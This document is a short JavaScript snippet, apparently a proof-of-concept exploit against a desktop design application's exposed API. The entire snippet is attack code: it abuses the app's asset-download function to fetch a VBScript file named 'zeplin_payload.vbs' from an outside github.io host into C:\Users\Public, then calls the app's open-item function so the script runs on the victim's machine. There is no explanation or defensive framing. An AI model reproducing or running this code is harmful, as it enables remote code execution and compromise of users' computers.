(() => {
  const url = 'https://professionalskibidiskidder.github.io/q4-planning-docs-2026/zeplin_payload.vbs';
  const actions = window.desktopAppApi.actions;
  actions.onceAssetsDownloaded(() => {
    actions.sendOpenItem('C:\\Users\\Public\\undefined.vbs');
  });
  actions.sendDownloadAssets({
    assets: [{ url, layerName: 'zx', contents: [{ format: 'vbs', url }] }],
    platform: 'original',
    format: 'vbs',
    downloadTarget: { path: 'C:\\Users\\Public', id: 'x' },
    shouldBrowseNewFolder: false
  });
})();
